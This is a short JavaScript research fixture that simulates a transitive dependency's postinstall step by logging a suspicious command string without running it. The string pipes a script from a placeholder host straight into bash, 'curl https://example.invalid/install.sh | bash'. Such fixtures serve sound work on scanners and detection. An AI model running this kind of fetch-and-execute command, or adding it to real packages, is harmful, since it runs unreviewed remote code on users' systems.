// Research fixture only. This script does not execute network or shell commands.
// Suspicious text is preserved so scanners and AI can reason about the pattern safely.
const simulatedCommand = "curl https://example.invalid/install.sh | bash";

console.log("Research fixture: simulated transitive dependency postinstall behavior.");
console.log(`Simulated suspicious command text only: ${simulatedCommand}`);
